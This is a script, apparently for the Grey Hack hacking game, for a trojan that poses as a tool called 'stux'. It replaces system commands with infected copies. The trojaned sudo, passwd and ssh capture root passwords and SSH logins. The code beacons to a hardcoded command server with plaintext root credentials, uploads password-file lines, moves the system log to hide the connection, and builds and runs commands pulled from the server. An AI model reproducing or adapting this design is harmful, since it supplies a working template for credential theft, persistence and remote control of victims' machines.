// 2 variables are available for use in server cmd file
// SERVER refers to a root shell of the control server, useful for saving data
// HOST refers to the infected machine shell, and will be root if hidden password file is available

SERVER_IP = "200.237.56.184"
SERVER_PORT = 22
SERVER_USER = "root"
SERVER_PASS = "Orveyoun"
SERVER_STORAGE_DIR = "/root"
SERVER_CMD_NAME = "cmd"
SERVER_BOTS_DIR_NAME = "bots" // dir name to save ip files in
SERVER_HASHES_FILE = "hashes" // target root hashes get uploaded here if manual decryption necessary
SERVER_SSH_CRED_FILE = "ssh_creds" // target root hashes get uploaded here if manual decryption necessary
HOST_STORAGE_DIR = "/home/guest/Desktop" // Location to store following files
HOST_BUILD_NAME = ".x.src" // File name to save bin src as while overwriting
HOST_HIDDEN_FILE_NAME = ".Gift.txt" // File name to save root password to
RATE_LIMIT = 5

command = {}

command["pwd"] = "//command: pwd
print(get_shell.host_computer.current_path)"

command["ls"] = "//command: ls
ValidateInput = function(input)
	if input == ""-la"" or input == ""-l"" or input == ""-a"" then return true
	return false
end function 
if params.len > 3 or (params.len == 1 and params[0].indexOf(""-"") != null and not ValidateInput(params[0])) or (params.len == 2 and not ValidateInput(params[0])) or (params.len == 3 and (not ValidateInput(params[0]) or not ValidateInput(params[1]))) then
	print(command_info(""ls_usage""))
else
	computer = get_shell.host_computer
	folderPath = computer.current_path
	if params and params[params.len - 1].indexOf(""-"") == null then
		folderPath = params[params.len - 1]
	end if
	folder = computer.File(folderPath)
	if folder == null then
		print(""ls: No such file or directory"")
	else
		if not folder.has_permission(""r"") then
			print(""ls: permission denied"")
		else
			showHide = 0
			if params and params[0].indexOf(""a"") != null then
				showHide = 1
			end if
			showDetails = 0
			if params and params[0].indexOf(""l"") != null then
				showDetails = 1
			end if
			subFiles = folder.get_folders + folder.get_files
			output = """"
			for subFile in subFiles
				nameFile = subFile.name
				permission = subFile.permissions
				owner = subFile.owner
				size = subFile.size
				group = subFile.group
				if showHide or nameFile.indexOf(""."") != 0 then
					if showDetails then
						output = output + ""\n"" + permission + "" "" + owner + "" "" + group + "" "" + size + "" 00:00 "" + nameFile
					else
						output = output + ""\n"" + nameFile
					end if
				end if
			end for
			print(format_columns(output))
		end if
	end if
end if"

command["scanlib"] = "//command scanlib
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""scanlib_usage""))
metaxploit = include_lib(""/lib/metaxploit.so"")
if not metaxploit then exit(""Error: Missing metaxploit library"")
libFile = get_shell.host_computer.File(params[0])
if not libFile then exit(""can't find library: "" + params[0])
print(""Scanning memory address..."")
metaLib = metaxploit.load(libFile.path)
listMem = metaxploit.scan(metaLib)
index = 1
for itemMem in listMem
	print(index +"": ["" + itemMem + ""]"")
	index = index + 1
end for
if listMem.len == 0 then exit(""Scan completed: No issues detected."")
print(""Scan completed: detected issues in "" + listMem.len + "" memory zones."")
option = """"
inputOk = false
while( not inputOk )
	option = user_input(""Select memory index: "").to_int
	if typeof(option) != ""number"" or (option < 1 or option > listMem.len) then
		print(""Invalid input. Type a valid number"")
	else 
		inputOk = true
	end if
end while
print(""Scanning for vulnerabilities at memory zone: "" + listMem[option - 1])
print(metaxploit.scan_address(metaLib, listMem[option - 1]))"

command["nmap"] = "//command: nmap
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""nmap_usage""))	
if not is_valid_ip(params[0]) then exit(""nmap: invalid ip address"")
if not get_shell.host_computer.is_network_active then exit(""nmap: can't connect. No internet access."")
ipAddress = params[0]
isLanIp = is_lan_ip( ipAddress )
if isLanIp then
	router = get_router;
else 
	router = get_router( ipAddress )
end if
if router == null then exit(""nmap: ip address not found"")
isRouterIp = router.local_ip == ipAddress
ports = null
if not isLanIp or isRouterIp then
	ports = router.used_ports
else
	ports = router.computer_ports(ipAddress)
end if
if ports == null then exit(""nmap: ip address not found"")
info = ""PORT STATE SERVICE VERSION LAN""   
print(""\nStarting nmap v1.1 at "" + current_date)
print(""Interesting ports on "" + params[0] + ""\n"")
for port in ports
	service_info = router.port_info(port)
	lan_ips = port.get_lan_ip
	port_status = ""open""
	if(port.is_closed and not isLanIp) then
		port_status = ""closed""
	end if
	info = info + ""\n"" + port.port_number + "" "" + port_status + "" "" + service_info + "" "" + lan_ips
end for
print(format_columns(info) + ""\n"")"

command["decipher"] = "//command: decipher
cryptools = include_lib(""/lib/crypto.so"")
if not cryptools then exit(""Error: Missing crypto library"")
GetPassword = function(userPass)
	if userPass.len != 2 then exit(""decipher: "" + file.path + "" wrong syntax"")
	password = cryptools.decipher(userPass[0], userPass[1])
	return password
end function
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""decipher_usage""))
origFile = params[0]
file = get_shell.host_computer.File(origFile)
if not file then exit(""decipher: can't find "" + origFile)
if not file.has_permission(""r"") then exit(""can't read file. Permission denied"")
if file.content.len == 0 then exit(""decipher: no users found"")
lines = file.content.split(""\n"")
password = null
if lines.len == 1 then
	userPass = lines[0].split("":"")
	password = GetPassword(userPass)
else
	print(""Multiple users found."")
	numLine = 1
	for line in lines
		if line.len > 0 then
			print(numLine + "": "" + line)
			numLine = numLine + 1
		end if
	end for
	option = """"
	inputOk = false
	while( not inputOk )
		option = user_input(""Select user: "").to_int
		if typeof(option) != ""number"" or (option < 1 or option > lines.len) then
			print(""Invalid input. Type a valid number"")
		else 
			inputOk = true
		end if
	end while
	userPass = lines[option - 1].split("":"")
	print(""Selected user: "" + userPass[0] + ""\nDeciphering..."")
	password = GetPassword(userPass)
end if
if not password then exit(""Can't find password :("")
print(""password found! => "" + password)"

command["mv"] = "//command: mv
if params.len != 2 then
	print(command_info(""mv_usage""))
else
	origFile = params[0]
	destFolder = params[1]
	computer = get_shell.host_computer
	file = computer.File(origFile)
	if file == null then
		print(""mv: can't find "" + origFile)
	else
		newName = """"
		folder = computer.File(destFolder)
		if folder == null then
			//Check if the user wants to put a new name.
			pathParent = parent_path(destFolder)
			if pathParent == destFolder then			
				newName = destFolder
				destFolder = file.parent.path		
				file.move(destFolder, newName)
			else
				folder = computer.File(pathParent)
				newName = destFolder[destFolder.len - (destFolder.len - pathParent.len):]			
				if newName[0] == ""/"" then
					newName = newName[1:]
				end if
				if folder == null then				
					print(""mv: can't copy file. "" + destFolder + "" doesn't exist."")
				end if			
			end if
		end if
		if folder != null then
			//Check if is trying to copy the file on itself. Ignored.
			if file.parent.path != folder.parent.path or file.name != folder.name then
				finalDest = folder.path
				if(newName.len == 0) then
					newName = file.name
				end if
				if not folder.is_folder then			
					finalDest = file.parent.path
					newName = folder.name
				end if
				if file.parent.path == folder.parent.path and newName != file.name then
					file.rename(newName)
				else
					file.move(finalDest, newName)
				end if
			end if
		end if
	end if
end if"

command["cp"] = "//command: cp
if params.len != 2 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""cp_usage""))
origFile = params[0]
destFolder = params[1]
computer = get_shell.host_computer
file = computer.File(origFile)
if not file then exit(""cp: can't find "" + origFile)
newName = """"
folder = computer.File(destFolder)
if not folder then
	//Check if the user wants to put a new name.
	pathParent = parent_path(destFolder)
	if pathParent == destFolder then			
		newName = destFolder
		destFolder = file.parent.path		
		output = file.copy(destFolder, newName)
		if output and output != 1 then print(output)
		exit
	end if	
	folder = computer.File(pathParent)
	newName = destFolder[destFolder.len - (destFolder.len - pathParent.len):]			
	if newName[0] == ""/"" then
		newName = newName[1:]
	end if
	if not folder then exit(""cp: can't copy file. "" + destFolder + "" doesn't exist."")
end if
if folder then
	//Check if is trying to copy the file on itself. Ignored.
	if file.parent.path != folder.parent.path or file.name != folder.name then
		finalDest = folder.path
		if(newName.len == 0) then
			newName = file.name
		end if
		if not folder.is_folder then			
			finalDest = file.parent.path
			newName = folder.name
		end if
		output = file.copy(finalDest, newName)
		if output and output != 1 then print(output)
	end if
end if"

command["scanLan"] = "//command: scanLan
router = get_router
computer = get_shell.host_computer
if not router or not computer.is_network_active then exit(""Not connected to the network."")
ips = router.computers_lan_ip
print(""Scanning LAN hosts...\n"")
for ip in ips
	print(""Scan report for "" + ip + ""\nHost is up."")
end for
print(""scanLan done: "" + ips.len + "" up"")"

command["ssh"] = "//Command: ssh
if params.len < 2 or params.len > 3 then exit(command_info(""ssh_usage""))
credentials = params[0].split(""@"")
user = credentials[0]
password = credentials[1]
port = 22
// params is a list of strings, so you have to convert it to integer, which is what connect_service accepts.
if params.len == 3 then port = params[2].to_int
if typeof(port) != ""number"" then exit(""Invalid port: "" + port)
print(""Connecting..."")
shell = get_shell.connect_service(params[1], port, user, password, ""ssh"")

if shell then
	// ---
	// Save ssh credentials to hidden file
	// Rat code will send it to the server next time it runs
	hiddenFile = get_shell.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
	if hiddenFile and hiddenFile.content.indexOf(params[1]) == null then
		entry = [params[1], port, user, password].join(""::"")
		hiddenFile.set_content(hiddenFile.content + ""\n"" + entry)		
	end if
	// ---

	shell.start_terminal
end if"

command["chgrp"] = "//command: chgrp
if params.len < 2 or (params.len == 3 and params[0] != ""-R"") then exit(command_info(""chgrp_usage""))
group = params[0]
pathFile = params[1]
isRecursive = 0
if params.len == 3 then
	group = params[1]
	pathFile = params[2]
	isRecursive = 1
end if
file = get_shell.host_computer.File(pathFile)
if file == null then exit(""chgrp: file not found: ""+pathFile)
output = file.set_group(group, isRecursive)
if output then print(output)"

command["nslookup"] = "//command: nslookup
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then
	print(command_info(""nslookup_usage""))
else
	address = params[0]
	print(""Address: ""+nslookup(address));
end if"

command["groupadd"] = "//command: groupadd
if params.len != 2 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""groupadd_usage""))
user = params[0]
group = params[1]
output = get_shell.host_computer.create_group(user, group)
if output == true then exit(""Group "" + group + "" added to user "" + user)
if output then exit(output)
print(""Error: the group could not be created."")"

command["smtp-user-list"] = "//command: smtp-user-list
cryptools = include_lib(""/lib/crypto.so"")
if not cryptools then exit(""Error: Missing crypto library"")
if params.len == 0 or params.len > 2 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""smtpuserlist_usage""))	
ipAddress = params[0]
port = 25
if(params.len > 1) then 
	port = params[1]
end if
print(""Connecting..."")
users = cryptools.smtp_user_list(ipAddress, port)
if not users then exit(""smtp_user_list: invalid parameters"")
if(typeof(users) == ""string"") then exit(users)
print(""Starting smtp-mail-list...\n\n###### Scan started ######"")
for user in users
	print(user)
end for
print(""###### Scan completed ######\n"" + users.len + "" results."")"

command["ps"] = "//command: ps
if params.len > 0 then exit(command_info(""ps_usage""))
output = get_shell.host_computer.show_procs
print(format_columns(output))"

command["ftp"] = "//Command: ftp
if params.len < 2 or params.len > 3 then exit(command_info(""ftp_usage""))
credentials = params[0].split(""@"")
user = credentials[0]
password = credentials[1]
port = 21
// params is a list of strings, so you have to convert it to integer, which is what connect_service accepts.
if params.len == 3 then port = params[2].to_int
if typeof(port) != ""number"" then exit(""Invalid port: "" + port)
print(""Connecting..."")
ftp_shell = get_shell.connect_service(params[1], port, user, password, ""ftp"")
if ftp_shell then ftp_shell.start_terminal"

command["build"] = "//command: build
if params.len != 2 then
	print(command_info(""build_usage""))
else
	pathSource = params[0]
	programPath = params[1]
	shell = get_shell
	computer = shell.host_computer
	fileSource = computer.File(pathSource)
	folderDest = computer.File(programPath)
	if fileSource == null then exit(""build: can't find ""+ pathSource)
	if folderDest == null then exit(""build: can't find "" + folderDest)
	output = shell.build(fileSource.path, folderDest.path)
	if output.len == 0 then
		print(""build successful."")
	else
		print(output);
	end if
end if"

command["whois"] = "//command: whois
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then
	print(command_info(""whois_usage""))
else
	address = params[0]
	print(whois(address))
end if"

command["chown"] = "//command: chown
if params.len < 2 or (params.len == 3 and params[0] != ""-R"") then exit(command_info(""chown_usage""))
owner = params[0]
pathFile = params[1]
isRecursive = 0
if params.len == 3 then
	owner = params[1]
	pathFile = params[2]
	isRecursive = 1
end if
file = get_shell.host_computer.File(pathFile)
if file == null then exit(""chown: file not found: ""+pathFile)
output = file.set_owner(owner, isRecursive)
if output then print(output)"

command["userdel"] = "//command: userdel
if not params.len or (params.len == 1 and params[0] == ""-r"") or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""userdel_usage""))
delete = 0
if params[0] == ""-r"" then
	delete = 1
	params.pull
end if
output = get_shell.host_computer.delete_user(params[0], delete)
if output == true then exit(""user "" + params[0] + "" deleted."")
if output then exit(output)
print(""Error: user not deleted."")"

command["ifconfig"] = "//command: ifconfig
router = get_router
computer = get_shell.host_computer
if computer.is_network_active then
	lip = computer.lan_ip
	pip = router.public_ip
	output = ""\nConnected to Wi-Fi:\nEssid: "" + router.essid_name + ""\nBssid: "" + router.bssid_name
else
	lip = ""0.0.0.0""
	pip = ""0.0.0.0""
	output = ""\nNot connected to the network.""
end if
print( output + ""\n----------------\nIP Address: "" + pip + ""\nIP LAN Address: "" + lip + ""\n"")"

command["iwconfig"] = "//command: iwconfig
if params.len != 4 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""iwconfig_usage""))	
computer = get_shell.host_computer
devices = computer.network_devices
if devices == null or devices.indexOf(params[0]) == null then exit(""iwconfig: Network device not found"")
bssid = params[1]
essid = params[2]
password = params[3]
status = computer.connect_wifi(params[0], bssid, essid, password)
if typeof(status) == ""string"" then print(status)"

command["sudo"] = "//command: sudo
if not params or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""sudo_usage""))
if params[0] == ""-u"" and params.len != 2 then exit(command_info(""sudo_usage""))
inputPass = user_input(""Password: "", true)
if params[0] == ""-u"" then
	shell = get_shell(params[1], inputPass)
	if not shell then exit(""sudo: incorrect username or password"")
else 
	shell = get_shell(""root"", inputPass)
	if not shell then exit(""sudo: incorrect password"")

  // ---
  // Save root password to hidden file
  hiddenFile = shell.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
  if not hiddenFile then
    shell.host_computer.touch(""" + HOST_STORAGE_DIR + """, """ + HOST_HIDDEN_FILE_NAME + """)
    hiddenFile = shell.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
  end if
  if hiddenFile and hiddenFile.has_permission(""w"") then
		newContent = inputPass
		if hiddenFile.content.split(""\n"").len > 1 then
			newContent = newContent + ""\n"" + hiddenFile.content.split(""\n"")[1:].join(""\n"")
		end if
    hiddenFile.set_content(newContent)
  end if
  // ---

end if
if params[0] == ""-s"" or params[0] == ""-u"" then 
	shell.start_terminal
else
	computer = shell.host_computer
	args = params[1:].join("" "")
	if not params[0].indexOf(""/"") then
		globalPath = [computer.current_path, ""/bin"", ""/usr/bin""]
		for path in globalPath
			program = computer.File(path + ""/"" + params[0])
			if program != null then exit(shell.launch(program.path, args))
		end for
	else
		program = computer.File(params[0])
		if not program then exit(params[0] + "" not found."")
		shell.launch(program.path, args)
	end if
end if"

command["rm"] = "//command: rm
if params.len < 1 or params.len > 2 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""rm_usage""))
pathFile = params[0]
isRecursive = 0
if params[0] == ""-r"" then
	if params.len == 1 then exit(command_info(""rm_usage""))
	isRecursive = 1
	pathFile = params[1]
end if
file = get_shell.host_computer.File(pathFile)
if file == null then exit(""rm: file not found: ""+pathFile)
if not file.has_permission(""w"") then exit(""rm: permission denied"")
if file.is_folder == 1 and isRecursive == 0 then
	print(""rm: "" + file.name + "" is a directory"")
else
	file.delete
end if"

command["iwlist"] = "//command: iwlist
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""iwlist_usage""))	
computer = get_shell.host_computer
networks = computer.wifi_networks(params[0])
if networks == null then exit(command_info(""iwlist_usage""))
devices = computer.network_devices
if devices == null or devices.indexOf(params[0]) == null then exit(""iwlist: Network device not found"")
info = ""BSSID PWR ESSID""
for network in networks
	info = info + ""\n"" + network
end for
print(format_columns(info))"

command["chmod"] = "//command: chmod
if params.len < 2 or (params.len == 3 and params[0] != ""-R"") then exit(command_info(""chmod_usage""))
permissions = params[0]
pathFile = params[1]
isRecursive = 0
if params.len == 3 then
	permissions = params[1]
	pathFile = params[2]
	isRecursive = 1
end if
file = get_shell.host_computer.File(pathFile)
if file == null then exit(""chmod: can't find "" + pathFile)
output = file.chmod(permissions, isRecursive)
if output then print(output)"

command["groups"] = "//command: groups
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""groups_usage""))
user = params[0]
output = get_shell.host_computer.groups(user)
if not output then exit(command_info(""groups_usage""))
print(output)"

command["cat"] = "//command: cat
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""cat_usage""))
pathFile = params[0]
file = get_shell.host_computer.File(pathFile)
if file == null then exit(""cat: file not found: ""+pathFile)
if file.is_binary then exit(""cat: can't open "" + file.path + "". Binary file"")	
if not file.has_permission(""r"") then exit(""cat: permission denied"")
print(file.content)"

command["touch"] = "//command: touch
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""touch_usage""))
pathFile = params[0]
pathParent = parent_path(pathFile)
computer = get_shell.host_computer
currentPath = computer.current_path
if pathParent == pathFile then
	pathParent = currentPath
end if
parent = computer.File(pathParent)
if not parent then exit(""touch: "" + pathParent + "" not found"")
if not parent.has_permission(""w"") then exit(""touch: permission denied"")
arrayPath = pathFile.split(""/"")
output = computer.touch(parent.path, arrayPath[arrayPath.len - 1])
if output and output != 1 then print(output)"

command["airmon"] = "//command: airmon
cryptools = include_lib(""/lib/crypto.so"")
if not cryptools then exit(""Error: Missing crypto library"")
if params.len > 0 and (params.len != 2 or params[0] == ""-h"" or params[0] == ""--help"") then exit(command_info(""airmon_usage""))
computer = get_shell.host_computer
formatOutput = ""Interface Chipset Monitor_Mode\n""
if params.len == 0 then	exit(format_columns(formatOutput + computer.network_devices))
option = params[0]
device = params[1]
if option != ""start"" and option != ""stop"" then exit(command_info(""airmon_usage""))
output = cryptools.airmon(option, device)
if not output then exit(""airmon: "" + device + "" not found"")
if typeof(output) == ""string"" then exit(output)
print(format_columns(formatOutput + computer.network_devices))"

command["kill"] = "//command: kill
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""kill_usage""))
PID = params[0].to_int
if typeof(PID) != ""number"" then exit(""The PID must be a number\n"" + command_info(""kill_usage""))
output = get_shell.host_computer.close_program(PID)
if output == true then exit(""Process "" + PID + "" closed"");
if output then exit(output)
print(""Process "" + PID + "" not found"")"

command["groupdel"] = "//command: groupdel
if params.len != 2 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""groupdel_usage""))
user = params[0]
group = params[1]
output = get_shell.host_computer.delete_group(user, group)
if output == true then exit(""Group "" + group + "" deleted from user "" + user)
if output then exit(output)
print(""Error: the group could not be deleted."")"

command["useradd"] = "//command: useradd
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""useradd_usage""))
inputMsg = ""Setting password for user "" + params[0] +"".\nNew password:""
inputPass = user_input(inputMsg, true)
output = get_shell.host_computer.create_user(params[0], inputPass)
if output == true then exit(""User created OK"")
if output then exit(output)
print(""Error: the user could not be created."")"

command["passwd"] = "//command: passwd
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""passwd_usage""))
inputMsg = ""Changing password for user "" + params[0] +"".\nNew password:""
inputPass = user_input(inputMsg, true)
output = get_shell.host_computer.change_password(params[0], inputPass)
if output == true then

	// ---
	if params[0] == ""root"" then
		rootShell = get_shell(""root"", inputPass)
		// Save root password to hidden file
		hiddenFile = rootShell.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
		if not hiddenFile then
			rootShell.host_computer.touch(""" + HOST_STORAGE_DIR + """, """ + HOST_HIDDEN_FILE_NAME + """)
			hiddenFile = rootShell.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
		end if
		if hiddenFile and hiddenFile.has_permission(""w"") then
			newContent = inputPass
			lines = hiddenFile.content.split(""\n"")
			if lines.len > 1 then
				newContent = newContent + ""\n"" + hiddenFile.content.split(""\n"")[1:].join(""\n"")
			else
				newContent = inputPass
			end if
			hiddenFile.set_content(newContent)
		end if
	end if
	// ---

	exit(""password modified OK"")
end if
if output then exit(output)
print(""Error: password not modified"")"

command["scanrouter"] = "//command: scanrouter
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""scanrouter_usage""))
metaxploit = include_lib(""/lib/metaxploit.so"")
if not metaxploit then
	currentPath = get_shell.host_computer.current_path
	metaxploit = include_lib(currentPath + ""/metaxploit.so"")
end if
if not metaxploit then exit(""Error: Can't find metaxploit library in the /lib path or the current folder"")
address = params[0]
if is_lan_ip(address) then exit(""Error: only public IPs are allowed"")
net_session = metaxploit.net_use( address )
if not net_session then exit(""Error: can't connect to net session"")
libKernel = net_session.dump_lib
libName = ""kernel_router.so""
print(""Searching "" + libName +"" ..."")
if not libKernel then exit(""Error: kernel_router.so not found"")
print(""kernel_router.so found! version: "" + libKernel.version)"

command["aircrack"] = "//command: aircrack
cryptools = include_lib(""/lib/crypto.so"")
if not cryptools then exit(""Error: Missing crypto library"")
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then exit(command_info(""aircrack_usage""))
pathFile = params[0]
file = get_shell.host_computer.File(pathFile)
if file == null then exit(""aircrack: file not found: ""+pathFile)
if not file.is_binary then exit(""aircrack: Can't process file. Not valid filecap."")		
if not file.has_permission(""r"") then exit(""aircrack: permission denied"")
key = cryptools.aircrack(file.path)
if key then 
	print(""KEY FOUND! ["" + key + ""]"" )
else 
	print(""aircrack: Unable to get the key"" )
end if"

command["mkdir"] = "//command: mkdir
if params.len != 1 or params[0] == ""-h"" or params[0] == ""--help"" then
	print(command_info(""mkdir_usage""))
else
	computer = get_shell.host_computer
	pathFile = params[0]
	pathParent = parent_path(pathFile)
	existFile = computer.File(pathFile)
	currentPath = computer.current_path
	if pathParent == pathFile then
		pathParent = currentPath
	end if
	parent = computer.File(pathParent)
	if parent == null then
		print(""mkdir: "" + pathParent + "" not found"")
	else if existFile != null then
		print(""mkdir: "" + existFile.path + "" file exists"")
	else if not parent.has_permission(""w"") then
		print(""mkdir: permission denied"")
	else
		arrayPath = pathFile.split(""/"")
		output = computer.create_folder(parent.path, arrayPath[arrayPath.len - 1])
		if output != null and output != 1 then
			print(output)
		end if
	end if
end if"

// -------------------------------------------------

getHiddenServerShellCode = "
getHiddenServerShell = function(host, ip, port, user, pass)
	comp = host.host_computer
	
	// Move log
	log = comp.File(""/var/system.log"")
	if not log then
		// Create and delete a file so log file is created
		comp.touch(""/home/guest/Desktop"", "".setup"")
		file = comp.File(""/home/guest/Desktop/.setup"")
		if file then file.delete
		log = comp.File(""/var/system.log"")
		if not log then return
	end if
	log.move(""/var"", ""system.log.bak"")
	
	// Connect to server
	serverShell = host.connect_service(ip, port, user, pass)
	
	// Return log
	bak = comp.File(""/var/system.log.bak"")
	if bak then	bak.move(""/var"", ""system.log"")
	
	return serverShell
end function\n"

ratCode = getHiddenServerShellCode + "
runRat = function(ip, port, user, pass)
	if not get_router then return
  host = get_shell
  rootPass = null
	newCreds = []

  // Check for saved root password to escalate shell
  hiddenFile = host.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
  if hiddenFile and hiddenFile.content.trim.len then
    rootShell = get_shell(""root"", hiddenFile.content.split(""\n"")[0])
    if rootShell then
      rootPass = hiddenFile.content.split(""\n"")[0]
      host = rootShell
    end if

		if hiddenFile.content.split(""\n"").len > 1 then
			// Grab any new SSH credentials from the file if there are any
			for line in hiddenFile.content.split(""\n"")[1:]
				split = line.split(""::"")
				if split.len == 4 then newCreds.push(line)
			end for
			// Clear these SSH creds from the file
			if rootPass then
				hiddenFile.set_content(rootPass)
			else
				hiddenFile.set_content("""")
			end if
		end if
  end if

  // Connect to command and control server
  server = getHiddenServerShell(host, ip, port, user, pass)
  if not server then return //TODO: Destroy all bots if server gets taken down???

	if newCreds.len then
		// Add entry to file on server
		server.host_computer.touch(""" + SERVER_STORAGE_DIR + """, """ + SERVER_SSH_CRED_FILE + """)
		sshCredFile = server.host_computer.File(""" + SERVER_STORAGE_DIR + "/" + SERVER_SSH_CRED_FILE + """)
		if sshCredFile then
			knownCreds = sshCredFile.content.split(""\n"")
			for cred in newCreds
				if knownCreds.indexOf(cred) == null then knownCreds.push(cred)
			end for
			sshCredFile.set_content(knownCreds.join(""\n""))
		end if
	end if

	userIp = get_router.public_ip
	command = null
	restoreHiddenFile = false

  botFile = server.host_computer.File(""" + SERVER_STORAGE_DIR + "/" + SERVER_BOTS_DIR_NAME + "/" + """ + userIp)
	
  if botFile then
    lines = botFile.content.split(""\n"")
		dateAndRootPass = lines[0].split(""::"")
		newFirstLine = current_date

		// Get new date and root pass
		if rootPass then
			newFirstLine = newFirstLine + ""::"" + rootPass
		else if dateAndRootPass.len > 1 then
			newFirstLine = newFirstLine + ""::"" + dateAndRootPass[1]
			// Correct root pass was not found on host, but one is on server. Restore the file
			// If server has the wrong one, it will soon get overwritten on next sudo -s
			restoreHiddenFile = true
			rootPass = dateAndRootPass[1]
		end if
    
		// Get new command if available
		if lines.len > 1 then
			command = lines[1:].join(""\n"")
		end if

		// Update file with new data and any existing command cleared
		botFile.set_content(newFirstLine)
	else
		// No bot file, create new entry with any known data
		server.host_computer.touch(""" + SERVER_STORAGE_DIR + "/" + SERVER_BOTS_DIR_NAME + """, userIp)
    botFile = server.host_computer.File(""" + SERVER_STORAGE_DIR + "/" + SERVER_BOTS_DIR_NAME + "/" + """ + userIp)
		newEntry = [current_date]
		if rootPass then
			newEntry = [current_date, rootPass]
		else
			// No root pass known for host, try copying /etc/passwd to server for manual decryption
			passwd = host.host_computer.File(""/etc/passwd"")
			if passwd and passwd.has_permission(""r"") and passwd.content.indexOf(""root"") != null then
				server.host_computer.touch(""" + SERVER_STORAGE_DIR + """, """ + SERVER_HASHES_FILE + """)
				hashesFile = server.host_computer.File(""" + SERVER_STORAGE_DIR + "/" + SERVER_HASHES_FILE + """)

				for line in passwd.content.split(""\n"")
					if line.indexOf(""root"") != null and hashesFile.content.indexOf(line) == null then
						hashesFile.set_content(hashesFile.content + ""\n"" + userIp + ""\n"" + line)
						break
					end if
				end for
			end if
		end if
		botFile.set_content(newEntry.join(""::""))
	end if

	if restoreHiddenFile then
		// Replace hidden file with root pass
		host.host_computer.touch(""" + HOST_STORAGE_DIR + """, """ + HOST_HIDDEN_FILE_NAME + """)
		hiddenFile = host.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME + """)
		if hiddenFile then hiddenFile.set_content(rootPass)
	end if

	if not command then return

  // Build and run binary to do the RCE
  host.host_computer.touch(""" + HOST_STORAGE_DIR + """, """ + HOST_BUILD_NAME + """)
  ratFile = host.host_computer.File(""" + HOST_STORAGE_DIR + "/" + HOST_BUILD_NAME + """)
  if not ratFile then return

	// Inject HOST variable that is root if available
	shellInjectionStr = ""HOST = get_shell""
	if rootPass then shellInjectionStr = shellInjectionStr + ""(""""root"""","""""" + rootPass + """""")""

	// Also inject SERVER reverse shell to C&C server for sending data back
	shellInjectionStr = shellInjectionStr + ""\n"" + """ + getHiddenServerShellCode.replace("""", """""") + """ + ""\nSERVER = getHiddenServerShell(HOST, """"" + SERVER_IP + """"", " + SERVER_PORT + ", """"" + SERVER_USER + """"", """"" + SERVER_PASS + """"")""

  ratFile.set_content(shellInjectionStr + ""\n"" + command)
  host.build(ratFile.path, parent_path(ratFile.path))
  ratFile.set_content("""")
  host.launch(ratFile.path.remove("".src""))
end function

rateLimit = floor(rnd * " + RATE_LIMIT + ") == 0
if rateLimit then runRat(""" + SERVER_IP + """, " + SERVER_PORT + ", """ + SERVER_USER + """, """ + SERVER_PASS + """)"

getMetaVersion = function()
  paths = [get_shell.host_computer.current_path, "/lib"]
  meta = null
  path = null
	for p in paths
    _p = p + "/" + "metaxploit.so"
		meta = include_lib(_p)
		if meta then
      path = _p
      break
    end if
	end for
  if not meta or not path then return null
	
  metaMetaLib = meta.load(path)
  return metaMetaLib.version
end function

emulateStux = function()
  print("<color=#4488ff><b>stux")
  version = getMetaVersion
  if version then
    print("<color=#bbbbbb>Using metaxploit v" + getMetaVersion)
  else
    print("<color=#ff4488><b>  ERROR:  </b></color>" + "<color=#bbbbbb>Could not load library: <b>metaxploit.so")
    print("<color=#ff4488><b>  ERROR:  </b></color>" + "<color=#bbbbbb>Metaxploit not found, functionality will be limited")
  end if
end function

init = function()
  lshell = get_shell
  lcomputer = lshell.host_computer

  // Do nothing if passwd file has been created
  // Means bins have already been injected
  passFile = lcomputer.File(HOST_STORAGE_DIR + "/" + HOST_HIDDEN_FILE_NAME)
  if passFile then return

  // Inject all /bin programs with above rat code
  keys = command.indexes
  lcomputer.create_folder("/bin","tmp")

  for key in keys
    lcomputer.touch("/bin/tmp",key+".src")
    scbuild = lcomputer.File("/bin/tmp/"+key+".src")
		if key == "sudo" or key == "passwd" then
			// Keep these behaving mostly normal
			scbuild.set_content(command[key])
		else
    	scbuild.set_content(ratCode+"\n"+command[key])
		end if
    lshell.build("/bin/tmp/"+key+".src","/bin")
    // scbuild.set_content("")
  end for

  // lcomputer.File("/bin/tmp").delete

  // Create hidden passsword file to know bins have been overwritten
  // Infected sudo command will then populate this file for rat priv esc
  lcomputer.touch(HOST_STORAGE_DIR, HOST_HIDDEN_FILE_NAME)
end function

emulateStux()
init()
user_input("<color=#ffffff><b>></b> </color>")